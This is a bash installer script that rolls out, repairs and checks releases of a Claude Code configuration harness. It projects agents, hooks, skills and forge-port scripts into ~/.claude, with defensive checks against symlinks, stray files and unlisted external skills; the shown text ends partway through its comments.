#!/usr/bin/env bash
# install.sh — put a RELEASE of this harness into effect in ~/.claude.
#
# Releases are kept side by side in a store outside every workspace and outside
# ~/.claude (default ~/.claude-harness; override: CLAUDE_HARNESS_STORE, an
# absolute path outside every git checkout). Each release is a published tag's
# tree, exported without a git directory. ~/.claude links through
# <store>/current, so the harness in effect is the release rolled out — never
# the clone this script runs from, whatever its branch or state (REQ-1029,
# REQ-1045). Everything Claude Code writes at runtime stays in ~/.claude.
#
# Usage:
#   bash scripts/install.sh --set-origin <url>  pin where releases come from, in
#                                            the store: once per machine, before
#                                            the first rollout, and when they
#                                            move. Asks for "yes" on a terminal
#   bash scripts/install.sh --release <tag>  roll out a published release of the
#                                            pinned origin
#   bash scripts/install.sh --rollback       put the previous release back
#   bash scripts/install.sh                  repair the release in effect
#   bash scripts/install.sh --check          verify the machine against the
#                                            release in effect (any clone)
#   bash scripts/install.sh --check-workspace  verify THIS clone (runtime
#                                            leftovers, core.hooksPath)
#   --dry-run  print every action, change nothing;  --no-mcp  skip MCP
#   (a dry run of a rollout, a rollback or a repair still runs the verified
#   release's own install.sh, with your rights)
#   (all but --set-origin, which makes the store, a rollout's dry run and
#   --check-workspace need the store and its pinned origin)
#   bash scripts/install.sh --print-projection  print what is projected
# From a clone that is for the first rollout. After it, run the copy of the
# release in effect: bash ~/.claude-harness/current/scripts/install.sh [...]
set -euo pipefail

# The protocol by which one copy of this script hands a verified release over to
# that release's own copy (handoff, put_into_effect). It is read as text from the
# release, before anything of it is run (release_protocol_problem): one line, at
# the start of a line, once. Raise it with any change to HANDOFF_VARS, to what one
# of them means, or to what the invoking half leaves for the other to do.
# Whoever raises it from N-1 to N keeps the ways working that protocol_way_out
# names: up, the installer of N (a fresh clone's, or <store>/previous's for a
# rollback) runs on a store that N-1 wrote; and down, the installer of N-1 (the
# same two) runs on a store that N wrote: its layout, manifests and pin. The
# release in effect is repaired and checked by its own copy.
INSTALL_PROTOCOL=1

REPO_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
# Every jq here runs without the user's ~/.jq (AB#1054): see home/hooks/jq-neutral.sh.
# shellcheck source=/dev/null
[ ! -f "$REPO_DIR/home/hooks/jq-neutral.sh" ] \
  || . "$REPO_DIR/home/hooks/jq-neutral.sh"
CLAUDE_DIR="$HOME/.claude"
# This script's own repo-relative path. Derived, not spelled, because
# --print-projection lists it: the projection DEFINITION is projected content
# too (see print_projection).
INSTALL_SELF_REL="$(basename "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)")/$(basename "${BASH_SOURCE[0]}")"

# Where projected content is READ from (SRC_DIR) and what the runtime links
# point THROUGH (LINK_ROOT). Both default to this checkout so a test that
# sources this file and calls one projection function still sees its fixture;
# main() points them at the release store before any mode runs — SRC_DIR at
# the release being judged, LINK_ROOT at <store>/current.
SRC_DIR="$REPO_DIR"
LINK_ROOT="$REPO_DIR"
# How a message names SRC_DIR when its path is not one to show: a rollout
# judges the release in its staging directory, which is gone when the run ends.
SRC_LABEL=''
# Why nothing in the copy SRC_DIR names may be run: it failed its verification, was
# not verified in this run (SR-33), or was not handed over to (R84). While it is
# set, skills_resolve_severity, the one place install.sh runs another script of a
# release, takes the strictest severity instead of asking it. Set wherever SRC_DIR
# is pointed at such a copy.
SRC_UNVERIFIED=''
# The clone a legacy ~/.claude symlink may lead into (migrate_from_symlink):
# this checkout, unless a verified release's copy was told of another.
CLONE_DIR=''
# How a message names this script to the Operator: repo-relative for a clone's
# copy, by its path in the store for a release's own (self_command).
SELF_CMD='bash scripts/install.sh'

# DEFERRED: AB#1134 (CR-21, CR-24, R41, R43, R44, R46, R47, R48, R49, R51, R52)
MODE=repair
DRY_RUN=0
DO_MCP=1
RELEASE_TAG=''
SET_ORIGIN_URL=''
SET_ORIGIN_ASKED=0

# ── The handoff's state ──────────────────────────────────────────────────────
# What the invoking installer tells the release's own (handoff), as environment
# variables named INSTALL_HANDOFF_<name>: the whole set, and data only.
#   STORE MODE TAG   the release store, release|rollback|repair|check, the release
#   WORK             the run's work directory in the store (run_work)
#   DRY_RUN NO_MCP   1 or 0
#   FROM             clone or release: where the Operator started the run
#   CLONE            that clone, only where ~/.claude is still a symlink
#   FINDINGS         how many problems workspace_step found in the clone
# They are taken out of the environment here, in every mode, so no other mode sees
# one that was set by hand and no child process is given one. put_into_effect
# alone reads the copies, and checks each before it uses it.
HANDOFF_VARS='STORE MODE TAG WORK DRY_RUN NO_MCP FROM CLONE FINDINGS'
unset HO_STORE HO_MODE HO_TAG HO_WORK HO_DRY_RUN HO_NO_MCP HO_FROM HO_CLONE HO_FINDINGS
HO_STORE='' HO_MODE='' HO_TAG='' HO_WORK='' HO_DRY_RUN='' HO_NO_MCP='' HO_FROM='' HO_CLONE='' HO_FINDINGS=''
handoff_take() {
  local name var
  for name in $HANDOFF_VARS; do
    var="INSTALL_HANDOFF_$name"
    printf -v "HO_$name" '%s' "${!var-}"
    unset "$var"
  done
}
handoff_take
# Set in the copy that was handed a release: it never hands one over itself.
HANDED=0

# shell_path <path> — <path> as a word to paste into a shell. One under $HOME is
# spelled ~/…: the permissions.ask rules for the store's own copy match that
# spelling, not the absolute path (SR-71).
shell_path() {
  local home="${HOME%/}"
  case "$1" in
    "$home"/?*) printf '%s/%q' '~' "${1#"$home"/}" ;;
    *) printf '%q' "$1" ;;
  esac
}

# Asking for a workspace to be put into effect is refused with the reason, not
# met with "unknown argument" (REQ-1045): there is no such mode.
refuse_workspace_request() {
  echo "install.sh: '$1' asks for a workspace to be put into effect — refused. The harness in effect is always a published release from the store (install.sh --release <tag>); a workspace's change is exercised by running its tests from the workspace, and reaches sessions only by being released." >&2
  exit 2
}

# --set-origin goes with no other mode: one of the two would be dropped unsaid.
refuse_set_origin_mix() {
  echo "install.sh: --set-origin goes with no other mode — pin the origin first, then run the other" >&2
  exit 2
}
# One spelling, and first (only --dry-run may stand before it): the
# permissions.ask rules for it (home/settings.base.json) match a literal prefix,
# so any other order or spelling taken here would run without the prompt (SR-60).
# What was given is not printed: it can hold a token.
# A release's copy names its store's `current`, the path those rules list, wherever
# in that store it was started; without a `current`, the path that was started
# (SR-72). The store is not resolved yet: it is told by where this copy lies.
refuse_set_origin_spelling() {
  local at="$REPO_DIR" phys s
  if [ ! -e "$REPO_DIR/.git" ]; then
    phys="$(cd -P "$REPO_DIR" 2>/dev/null && pwd)" || phys=''
    case "$phys" in ?*/releases/*) phys="${phys%/releases/*}" ;; *) phys='' ;; esac
    for s in "$HOME/.claude-harness" "$phys"; do
      [ -n "$phys" ] && [ ! -L "$s" ] && [ "$s" -ef "$phys" ] || continue
      [ -L "$s/current" ] && [ -f "$s/current/$INSTALL_SELF_REL" ] || continue
      at="$s/current"
      break
    done
    SELF_CMD="bash $(shell_path "$at/$INSTALL_SELF_REL")"
  fi
  echo "install.sh: --set-origin is given first and its URL as an argument of its own: $SELF_CMD --set-origin <url>" >&2
  exit 2
}

ARG_BEFORE=0
while [ "$#" -gt 0 ]; do
  case "$1" in
    --dry-run) DRY_RUN=1; shift; continue ;;
    --set-origin)
      [ "$MODE" = repair ] || refuse_set_origin_mix
      [ "$ARG_BEFORE" -eq 0 ] || refuse_set_origin_spelling
      [ "$#" -ge 2 ] || { echo "install.sh: --set-origin needs a URL (try --help)" >&2; exit 2; }
      MODE=set-origin SET_ORIGIN_URL="$2" SET_ORIGIN_ASKED=1
      shift
      ;;
    --set-origin=*) refuse_set_origin_spelling ;;
    --check)   MODE=check ;;
    --check-workspace) MODE=check-workspace ;;
    --no-mcp)  DO_MCP=0 ;;
    --rollback) MODE=rollback ;;
    --release)
      [ "$#" -ge 2 ] || { echo "install.sh: --release needs a tag (try --help)" >&2; exit 2; }
      MODE=release RELEASE_TAG="$2"
      shift
      ;;
    --release=*) MODE=release RELEASE_TAG="${1#--release=}" ;;
    --print-projection) MODE=print-projection ;;
    --put-into-effect)
      # install.sh's own (handoff), so it is not in --help.
      if [ "$#" -ne 1 ] || [ "$ARG_BEFORE" -ne 0 ] || [ "$DRY_RUN" -ne 0 ]; then
        echo "install.sh: --put-into-effect takes no other argument" >&2
        exit 2
      fi
      MODE=put-into-effect
      ;;
    --workspace|--workspace=*|--from-workspace|--source|--source=*|--dev|--link-workspace)
      refuse_workspace_request "$1"
      ;;
    -h|--help)
      sed -n '2,32p' "${BASH_SOURCE[0]}" | sed 's/^# \{0,1\}//'
      exit 0
      ;;
    *)
      echo "install.sh: unknown argument '$1' (try --help)" >&2
      exit 2
      ;;
  esac
  ARG_BEFORE=1
  shift
done
[ "$SET_ORIGIN_ASKED" -eq 0 ] || [ "$MODE" = set-origin ] || refuse_set_origin_mix

# Writes happen only in a mode that writes, and never under --dry-run. The
# checks and the rollout's preflight clear APPLY themselves.
APPLY=1
case "$MODE" in
  check|check-workspace|print-projection|put-into-effect) APPLY=0 ;;
esac
[ "$DRY_RUN" -eq 0 ] || APPLY=0
# Set while a release is judged BEFORE it is put into effect (preflight). Every
# finding is made there — what already sits in ~/.claude included — so a
# finding keeps the release in effect unchanged (CR-6); the one thing it leaves
# to the apply pass is removing links install.sh made for an earlier release
# (stale_link).
PREFLIGHT=0

fail=0
failures=()

say()  { echo "$*"; }
ok()   { echo "ok:   $*"; }
act()  { echo "  →   $*"; }
warn() { echo "warn: $*" >&2; }
bad()  { failures+=("$1"); fail=1; echo "FAIL: $1" >&2; }

# Everything that mutates the filesystem funnels through here so --dry-run and
# --check are pure by construction rather than by remembering to guard.
do_apply() { [ "$APPLY" -eq 1 ]; }

# Set when --dry-run *would* have replaced a ~/.claude symlink with a real
# directory but didn't. Without this, every later existence test still resolves
# through the old symlink into the repo working tree and reports nonsense
# ("templates exists and is not a symlink" — it's the repo's own templates/).
VIRTUAL_MIGRATION=0
# Paths the virtual migration *would* have moved into ~/.claude, so dry-run can
# still answer "will this file exist by the time we get here?" correctly.
VIRTUAL_MIGRATED_PATHS=()

# Would this ~/.claude-relative path exist at this point of a real run?
runtime_path_present() {
  local rel="$1"
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    [ -f "$CLAUDE_DIR/$rel" ]
    return
  fi
  local p
  for p in ${VIRTUAL_MIGRATED_PATHS+"${VIRTUAL_MIGRATED_PATHS[@]}"}; do
    [ "$p" = "$rel" ] && return 0
  done
  return 1
}

# ── Projection map ────────────────────────────────────────────────────────────
# "<link path relative to ~/.claude>|<target path relative to repo>"
# A string, not a here-document: bash writes one to a temp file where it cannot
# use a pipe, and bash 3.2 puts that file in /var/tmp or /tmp whatever TMPDIR
# says (SR-43). No here-document or here-string is used in this script: text is
# handed over through a pipe or a process substitution (run_work).
PROJECTION_MAP='CLAUDE.md|home/CLAUDE.md
agents|home/agents
hooks|home/hooks
boards|scripts/boards
templates|templates
'
projections() { printf '%s' "$PROJECTION_MAP"; }

# Skills are projected per skill (see project_skills), all from this directory,
# each linked as ~/.claude/<SKILLS_LINK_REL>/<skill>.
SKILLS_SRC_REL='home/skills'
SKILLS_LINK_REL='skills'
# The shared settings source render_settings merges into ~/.claude/settings.json.
SETTINGS_BASE_REL='home/settings.base.json'

# ── Forge-port projection (AB#639 / REQ-635) ─────────────────────────────────
# The forge port is what a drain uses to propose a change. Onboarded projects
# do not carry a copy of it, so the drain's documented ladder is
# "scripts/forge/port.sh in this repo, else ~/.claude/forge/port.sh" — and the
# second rung only exists if install.sh puts it there. Without this projection
# every onboarded repo either reaches back into a canonical dotfiles-claude
# checkout by absolute path or improvises a raw `gh`/`az` call, which is the
# undeclared substitute path REQ-635 forbids.
#
# Projected FILE BY FILE rather than as one directory symlink because exactly
# one file in scripts/forge/ must NOT be projected: queue.sh. The integration
# queue runs the mandatory gate OF THE REPOSITORY BEING CHANGED, so it ships in
# that repository by design (docs/forge-port.md § The integration queue). A
# runtime copy at ~/.claude/forge/queue.sh would be a hidden fork that silently
# runs THIS repo's gate against someone else's default branch — the exclusion
# is mechanical here rather than left to prose in a skill.
FORGE_SRC_REL='scripts/forge'
FORGE_LINK_REL='forge'
FORGE_NOT_PROJECTED='queue.sh'
# The forge files that are candidates for projection — also the pattern port.sh
# discovers platforms by, and the pattern a stray is recognised by.
FORGE_PORT_GLOB='*.sh'

# Basenames of the forge files that get projected, one per line.
#
# A source entry that is ITSELF a symlink is skipped, never projected: `[ -f ]`
# follows symlinks, so a committed `scripts/forge/x.sh -> /outside/anything`
# would otherwise be laundered into the runtime as a legitimate-looking adapter
# that port.sh will source. Skipping is not enough on its own (a silent skip is
# just a quieter hole), so the callers also REPORT them — see
# forge_refuse_source_symlinks.
forge_port_files() {
  local f name
  for f in "$SRC_DIR/$FORGE_SRC_REL"/$FORGE_PORT_GLOB; do
    [ -L "$f" ] && continue
    [ -f "$f" ] || continue
    name="${f##*/}"
    case "$name" in
      "$FORGE_NOT_PROJECTED") continue ;;
    esac
    printf '%s\n' "$name"
  done
}

# Source entries that are symlinks, one per line — the set forge_port_files
# deliberately drops.
forge_source_symlinks() {
  local f
  for f in "$SRC_DIR/$FORGE_SRC_REL"/$FORGE_PORT_GLOB; do
    [ -L "$f" ] || continue
    printf '%s\n' "${f##*/}"
  done
}

# Report every symlinked source entry as a failure. Called from BOTH apply and
# --check: a source symlink is a supply-chain finding about the repository, and
# it is a finding whether or not anyone has run a projection yet.
forge_refuse_source_symlinks() {
  local name
  while IFS= read -r name; do
    [ -n "$name" ] || continue
    bad "$SRC_DIR/$FORGE_SRC_REL/$(skills_show "$name") is a symlink (→ $(skills_show "$(readlink "$SRC_DIR/$FORGE_SRC_REL/$name")")) — refusing to project it; the forge port must be real files in this repo, not a pointer outside it. Replace the link with the file, or delete it."
  done < <(forge_source_symlinks)
  return 0
}

# Entries in the RUNTIME forge directory that are not part of the projection,
# one per line.
#
# Enumerated with the same `find` port.sh itself uses to discover selectable
# platforms (`-maxdepth 1 -name '*.sh'`), NOT a shell glob: `"$dir"/*` skips
# dot-named files, so a planted `.evil.sh` was invisible to this scan while
# being perfectly visible — and sourceable — to the dispatcher. Mirroring the
# dispatcher's own view is the point; the set it can source is exactly the set
# that matters here, which is also why a non-sourceable straggler (a stray
# `.DS_Store`) is deliberately not a failure.
forge_strays() {
  local dir="$1" projected="$2" entry base
  [ -d "$dir" ] || return 0
  while IFS= read -r -d '' entry; do
    base="${entry##*/}"
    case "$projected" in
      *" $base "*) continue ;;
    esac
    # A link install.sh made for an earlier release is not a stray: it is
    # removed (or, by --check, reported) by forge_prune_stale.
    forge_link_is_ours "$entry" && continue
    printf '%s\n' "$base"
  done < <(find "$dir" -maxdepth 1 -name "$FORGE_PORT_GLOB" -print0 2>/dev/null)
}

# forge_link_is_ours <entry> — is <entry> exactly the link install.sh makes for
# a forge file of that name (through LINK_ROOT)? queue.sh never is: it is never
# projected, so a link by that name is always reported, never removed.
forge_link_is_ours() {
  local base="${1##*/}"
  [ "$base" != "$FORGE_NOT_PROJECTED" ] && [ -L "$1" ] \
    && [ "$(readlink "$1")" = "$LINK_ROOT/$FORGE_SRC_REL/$base" ]
}

# forge_prune_stale <dir> — the links install.sh made for forge files the
# release in effect no longer has (R1): removed by the apply pass before strays
# are judged, so a rollout or rollback between releases with different adapters
# leaves only the new release's port behind; failed by --check (stale_link).
forge_prune_stale() {
  local dir="$1" projected entry base
  [ -d "$dir" ] && [ ! -L "$dir" ] || return 0
  projected="$(forge_port_file_set)"
  while IFS= read -r -d '' entry; do
    base="${entry##*/}"
    case "$projected" in
      *" $base "*) continue ;;
    esac
    forge_link_is_ours "$entry" || continue
    stale_link "$entry"
  done < <(find "$dir" -maxdepth 1 -name "$FORGE_PORT_GLOB" -print0 2>/dev/null)
  return 0
}

# Report the strays found in <dir>. Shared by apply and --check so the two can
# never disagree about what counts as one. Never deletes anything: these are
# files in the user's home directory, and a projector that removes what it did
# not create is a worse failure mode than the drift it is reporting.
forge_report_strays() {
  local dir="$1" projected base
  projected="$(forge_port_file_set)"
  while IFS= read -r base; do
    [ -n "$base" ] || continue
    if [ "$base" = "$FORGE_NOT_PROJECTED" ]; then
      bad "$dir/$base exists — the integration queue must NOT be projected into the runtime; it ships in the repository being changed because it runs that repository's own gate. Remove it."
    else
      bad "$dir/$(skills_show "$base") is not part of the forge-port projection — port.sh would offer it as a selectable platform. Remove it (or add its source under $FORGE_SRC_REL/)."
    fi
  done < <(forge_strays "$dir" "$projected")
  return 0
}

# Is <path> usable as the runtime forge directory? A SYMLINK is refused rather
# than followed: every later check resolves through it, so the projection would
# certify a directory it never inspected — and port.sh, which resolves its own
# location with `cd -P`, would be looking somewhere else entirely. A plain file
# is refused too, because `mkdir -p` over one dies with a raw errno halfway
# through the run instead of saying what is wrong.
forge_dir_usable() {
  local dir="$1"
  if [ -L "$dir" ]; then
    bad "$dir is a symlink (→ $(skills_show "$(readlink "$dir")")) — the projected forge port must be a real directory; every check would otherwise resolve through the link and certify a directory it never inspected. Move it aside and re-run."
    return 1
  fi
  if [ -e "$dir" ] && [ ! -d "$dir" ]; then
    bad "$dir exists and is not a directory — move it aside and re-run."
    return 1
  fi
  return 0
}

# The same set as a space-delimited, space-padded string, for membership tests
# that must not decide an exit status through a pipe.
forge_port_file_set() {
  local name set=' '
  while IFS= read -r name; do
    [ -n "$name" ] || continue
    set="$set$name "
  done < <(forge_port_files)
  printf '%s' "$set"
}

# ── External-skills allowlist (AB#664 / REQ-383) ─────────────────────────────
# Claude Code loads every skill directory in ~/.claude/skills, and a skill is
# executable content: its instructions run with the session's permissions. Only
# two kinds of entry may sit there:
#   * a first-party skill — the link this script makes to
#     $SRC_DIR/home/skills/<name> (reviewed content in this repo), and
#   * an external skill whose name scripts/skills-allowlist.json lists, and
#     only as a REAL directory: an allowlisted name that is a symlink is a
#     finding, because the name was reviewed, not wherever the link points.
#     The one admitted symlink form is the exact projected link
#     ~/.claude/skills/<name> -> $SRC_DIR/home/skills/<name>, for a
#     home/skills entry that is first-party or allowlisted; when an allowlisted
#     home/skills entry is itself a symlink it is projected with a `note:` line
#     naming where it resolves.
# The list ships EMPTY, so at the top rung every external skill is denied.
# That every entry carries its rationale is a review convention (the artifact's
# // comment); nothing checks it mechanically yet.
# Anything else is an UNLISTED external skill: a hand-dropped directory, a link
# to anywhere else, a dot-named directory, and Claude Code's claude.ai sync
# folder `synced` (judged like any other entry). The claude.ai skill-sync
# channel itself is closed by `syncClaudeAiSkills: false` in the shared
# settings (gated by validate-config.sh's AB#663 section); this install-time
# deny is the backstop if a `synced` folder appears anyway.
#
# Exactly two names are EXEMPT, matched whole: `.trash` and `.staging`, the
# folders Claude Code itself manages in ~/.claude/skills. It does not load the
# skills NESTED in them (as the AB#664 security review read the 2.1.316 binary,
# not tested at runtime in this repository: with syncClaudeAiSkills false it
# moves disabled synced skills to .trash at the next launch, at depth 2 or
# deeper; .staging is its sync staging folder). Its loader would still read a
# SKILL.md directly inside either, so one with its own SKILL.md (a file or a
# link) is judged like any other entry. Otherwise each is exempt only as a real
# directory, and each exemption prints a `note:` line so the output says what
# was not judged; a symlinked .trash or .staging is still a finding.
#
# A home/skills entry is OFFERED FOR PROJECTION — external, needing the same
# allowlist entry — when it is itself a symlink (judged whatever it points at
# now, a missing target included, since `[ -d ]` follows links and a dangling
# one can resolve later) or when it is a real directory that CONTAINS a symlink
# anywhere inside it, or a directory it cannot fully search. home/skills being
# a symlink, or resolving anywhere but $SRC_DIR/home/skills through a
# symlinked parent, is a finding on its own: at the top rung nothing is
# projected from it.
#
# Severity follows the governance rung of the release being judged
# (scripts/governance-profile.sh, from its .claude/gate.json, both read from
# SRC_DIR — a rollout's staged export, never the clone this runs from, whose
# state does not decide the harness in effect, REQ-1029): at the TOP rung
# an unlisted entry is a failure, and apply does not link an unlisted source
# link; below the top rung it is a warning and the projection proceeds as
# before. A per-dial override does not lower it: only lowering the rung does,
# which is a tracked edit to gate.json. A posture that cannot be resolved counts
# as the top rung.
#
# The allowlist is read ONLY from the tracked artifact in this repo; nothing in
# ~/.claude (an untracked file anyone with write access to the runtime can
# edit) can add a name. A missing, unreadable or malformed artifact is a
# failure at every rung and is read as an EMPTY list, so every external skill
# is then unlisted. Nothing here deletes anything: an unlisted entry is reported
# and left where it is, for the same reason forge_report_strays never deletes.
#
# The allowlist names skills; it does not pin their content (which revision an
# external skill is at is AB#663's subject, not this one's).
SKILLS_ALLOWLIST_REL='scripts/skills-allowlist.json'
SKILLS_ALLOWLIST_SCHEMA='skills-allowlist/v1'
# A name that can be allowlisted: a plain directory name, no leading dot, no
# separator, no whitespace — so it can never be '.', '..' or a path, and never
# collides with the space-padded set below. jq's `$` also matches before a
# trailing newline, so the predicate rejects a newline separately.
SKILLS_NAME_ERE='^[A-Za-z0-9][A-Za-z0-9._-]{0,127}$'

# skills_allowlist_problems <file> — print why <file> is not a valid
# skills-allowlist/v1 artifact and return 1, or print nothing and return 0.
# The SINGLE predicate for the artifact: install.sh applies it on load and the
# validate-config.sh section "External-skills allowlist artifact is well-formed
# (scripts/skills-allowlist.json, AB#664)" sources this file and calls it, so
# the two cannot disagree. Messages never echo a value read from the file (an
# entry is named by its position), so a crafted name cannot forge a line.
# Two halves, so skills_allowlist_load can judge the CONTENT of one snapshot
# and extract the names from that same snapshot.
skills_allowlist_problems() {
  skills_allowlist_path_problems "$1" || return 1
  skills_allowlist_content_problems "$1"
}

skills_allowlist_path_problems() {
  local f="$1"
  if [ -L "$f" ]; then
    echo "is a symlink — the allowlist must be the tracked file itself, not a pointer elsewhere"
    return 1
  fi
  if [ ! -e "$f" ]; then echo "is missing"; return 1; fi
  if [ ! -f "$f" ]; then echo "is not a regular file"; return 1; fi
  if [ ! -r "$f" ]; then echo "is not readable"; return 1; fi
  return 0
}

skills_allowlist_content_problems() {
  local f="$1" n dups why
  # Exactly one JSON value: `jq empty` accepts an empty file and a stream of
  # several values, and either would let the file read differently than it
  # resolves.
  if ! n="$(jq -s 'length' "$f" 2>/dev/null)"; then echo "is not valid JSON"; return 1; fi
  if [ "$n" != 1 ]; then echo "holds $n JSON values, not exactly one"; return 1; fi
  if ! jq -e 'type == "object"' "$f" >/dev/null 2>&1; then echo "is not a JSON object"; return 1; fi
  # Duplicate top-level keys: jq keeps the LAST, a reviewer reads the first, so
  # {"allow":[],"allow":["x"]} would allow x behind an empty-looking list.
  # Counted over --stream events, the same way scripts/governance-profile.sh
  # counts them for gate.json (a key is counted once whatever its value).
  if ! dups="$(jq -rn --stream '
        reduce (inputs | select((length == 2 and (.[0] | length) == 1)
                             or (length == 1 and (.[0] | length) == 2)) | .[0][0]) as $k
          ({}; .[$k | tostring] += 1)
        | [to_entries[] | select(.value > 1)] | length' "$f" 2>/dev/null)"; then
    echo "could not be scanned for duplicate keys"
    return 1
  fi
  if [ "$dups" != 0 ]; then
    echo "repeats a top-level key — the last occurrence silently wins, so the file does not read the way it resolves"
    return 1
  fi
  if ! why="$(jq -r --arg schema "$SKILLS_ALLOWLIST_SCHEMA" --arg ere "$SKILLS_NAME_ERE" '
        def pos(f): first(.allow | to_entries[] | select(.value | f) | .key + 1);
        def plain: test($ere) and (contains("\n") | not);
        if (keys - ["//", "allow", "schema"]) != [] then
          "has a top-level key other than schema, allow and //"
        elif .schema != $schema then "does not declare schema \($schema)"
        elif has("//") and (.["//"] | type) != "string" then "has a // comment that is not a string"
        elif (.allow | type) != "array" then "has no allow array"
        elif any(.allow[]; type != "string") then "allow entry #\(pos(type != "string")) is not a string"
        elif any(.allow[]; plain | not) then
          "allow entry #\(pos(plain | not)) is not a plain skill directory name (letters, digits, . _ -, not starting with . _ or -)"
        elif (.allow | length) != (.allow | unique | length) then
          "allow entry #\(.allow as $a | first(range(1; $a | length) as $i | select($a[$i] | IN($a[0:$i][])) | $i + 1)) repeats an earlier entry"
        else empty end' "$f" 2>/dev/null)"; then
    echo "could not be judged (jq failed)"
    return 1
  fi
  if [ -n "$why" ]; then
    printf '%s\n' "$why"
    return 1
  fi
  return 0
}

# The loaded allowlist: a space-padded set of names (" a b "), filled once per
# run by skills_allowlist_load. Empty (" ") until loaded and whenever the
# artifact is invalid — the fail-closed reading.
SKILLS_ALLOW=' '
SKILLS_ALLOW_LOADED=0
# The file is read ONCE, into a snapshot in the run's work directory (RUN_WORK,
# in the store, which no agent session can write): the content is judged and the
# names are extracted from that same copy, so a file replaced between the two
# cannot load names that were never judged. A failure at any step is a FAIL and
# the list stays empty; so is a run with no work directory — the snapshot is
# made nowhere else.
skills_allowlist_load() {
  [ "$SKILLS_ALLOW_LOADED" -eq 1 ] && return 0
  SKILLS_ALLOW_LOADED=1
  SKILLS_ALLOW=' '
  local f="$SRC_DIR/$SKILLS_ALLOWLIST_REL" why='' snap names name
  if ! why="$(skills_allowlist_path_problems "$f")"; then
    :
  elif [ -z "$RUN_WORK" ]; then
    why="could not be snapshotted (the run has no work directory in the release store)"
  elif ! snap="$(mktemp "$RUN_WORK/skills-allowlist.XXXXXX" 2>/dev/null)"; then
    why="could not be snapshotted (the mktemp call failed)"
  else
    if ! cat -- "$f" >"$snap" 2>/dev/null || [ -L "$f" ]; then
      why="could not be read"
    elif ! why="$(skills_allowlist_content_problems "$snap")"; then
      :
    elif ! names="$(jq -r '.allow[]' "$snap" 2>/dev/null)"; then
      why="could not be read (jq failed extracting the allow entries)"
    fi
    rm -f "$snap"
  fi
  if [ -n "$why" ]; then
    bad "$f $why — the external-skills allowlist is read as EMPTY, so every skill in $CLAUDE_DIR/$SKILLS_LINK_REL that is not a projected first-party skill is unlisted. Restore the tracked file ({\"schema\":\"$SKILLS_ALLOWLIST_SCHEMA\",\"allow\":[]})."
    return 0
  fi
  while IFS= read -r name; do
    [ -n "$name" ] || continue
    SKILLS_ALLOW="$SKILLS_ALLOW$name "
  done < <(printf '%s\n' "$names")
  return 0
}

# skills_is_allowed <name> — is <name> on the loaded allowlist? A name that
# could never be allowlisted (whitespace, a separator, a leading dot…) is
# refused before the set lookup, so "a b" cannot match the set " a b ".
skills_is_allowed() {
  local name="$1"
  case "$name" in
    ''|[._-]*|*[!A-Za-z0-9._-]*) return 1 ;;
  esac
  case "$SKILLS_ALLOW" in
    *" $name "*) return 0 ;;
  esac
  return 1
}

# skills_show <name> — an entry name as it may appear in a message: shell-quoted
# in the C locale, so a control or non-ASCII byte in a planted name is printed
# escaped and cannot start or disguise a line. The RAW name is capped at 120
# bytes before it is quoted, so the cut can never fall inside an escape or
# before a closing quote: what is shown is always one complete quoted word.
skills_show() {
  local LC_ALL=C s="$1" cut=''
  if [ "${#s}" -gt 120 ]; then
    s="${s:0:120}" cut='...[truncated]'
  fi
  printf '%q%s' "$s" "$cut"
}

# show_text <text> — words this script did not write (git's error, the names of
# settings keys) as they may appear in a message: one line of printable ASCII, a
# newline or tab as a space and every other byte as '?', so nothing a clone, an
# origin's tree, a workspace or ~/.claude holds can start a line or steer the
# terminal (SR-45, SR-51); a whole path, too long for skills_show's cap, as well.
# A single name goes through skills_show, which keeps it exact. Text that is
# printable ASCII already is printed without a child process: every link is.
show_text() {
  local LC_ALL=C
  case "$1" in
    *[!\ -~]*) printf '%s' "$1" | LC_ALL=C tr '\n\t' '  ' | LC_ALL=C tr -c '[:print:]' '?' ;;
    *) printf '%s' "$1" ;;
  esac
}

# The severity of an unlisted external skill, resolved once per run and only
# when there is something to report: SKILLS_SEVERITY is fail or warn, and
# SKILLS_RUNG_NOTE says why. Resolving it RUNS the release's own
# scripts/governance-profile.sh, so a copy that is not verified (SRC_UNVERIFIED)
# is not asked: the top rung applies, whatever was resolved before. Nor is any
# copy asked where the bash that would run it is older than 5 (SR-43): the
# resolver uses here-strings, which bash 3.2 writes to /var/tmp or /tmp whatever
# TMPDIR says, where an agent could change the rung while it is read. (5.3 was
# seen to follow TMPDIR and 3.2 not to; what lies between was not tried.) Called
# directly, never in $(…), so the globals survive.
SKILLS_SEVERITY=''
SKILLS_RUNG_NOTE=''
skills_resolve_severity() {
  if [ -n "$SRC_UNVERIFIED" ]; then
    SKILLS_SEVERITY=fail
    SKILLS_RUNG_NOTE="$SRC_UNVERIFIED, so nothing in it is run to resolve its governance rung, and the top rung applies"
    return 0
  fi
  [ -n "$SKILLS_SEVERITY" ] && return 0
  local posture='' profile='' top='' rc=0 major
  # shellcheck disable=SC2016  # expanded by the bash that is asked
  major="$(bash -c 'printf %s "${BASH_VERSINFO[0]}"' 2>/dev/null)" || major=''
  case "$major" in
    ''|*[!0-9]*|[0-4])
      SKILLS_SEVERITY=fail
      SKILLS_RUNG_NOTE="the bash on PATH (version ${major:-unknown}) may write a here-string outside the run's work directory, where an agent could change it, so the release's governance resolver is not run, and the top rung applies; bash 5 or newer lets it be asked"
      return 0
      ;;
  esac
  posture="$(bash "$SRC_DIR/scripts/governance-profile.sh" --repo "$SRC_DIR" --with-vocabulary 2>/dev/null)" || rc=$?
  if [ "$rc" -eq 0 ]; then
    profile="$(printf '%s' "$posture" | jq -r '.profile // empty' 2>/dev/null)" || profile=''
    top="$(printf '%s' "$posture" | jq -r '.vocabulary.profiles[0].name // empty' 2>/dev/null)" || top=''
  fi
  if [ -z "$profile" ] || [ -z "$top" ]; then
    SKILLS_SEVERITY=fail
    SKILLS_RUNG_NOTE="the governance rung of ${SRC_LABEL:-$SRC_DIR} could not be resolved, so the top rung applies"
  elif [ "$profile" = "$top" ]; then
    SKILLS_SEVERITY=fail
    SKILLS_RUNG_NOTE="top rung '$(show_text "$top")'"
  else
    SKILLS_SEVERITY=warn
    SKILLS_RUNG_NOTE="rung '$(show_text "$profile")' is below the top rung '$(show_text "$top")', where this fails"
  fi
  return 0
}

# skills_finding <message> — report an unlisted external skill at the resolved
# severity. Returns 1 at fail severity (the caller must not project it) and 0
# at warn severity. SKILLS_FINDINGS counts every report, so --check can tell
# whether it reported anything (a warning adds nothing to `failures`).
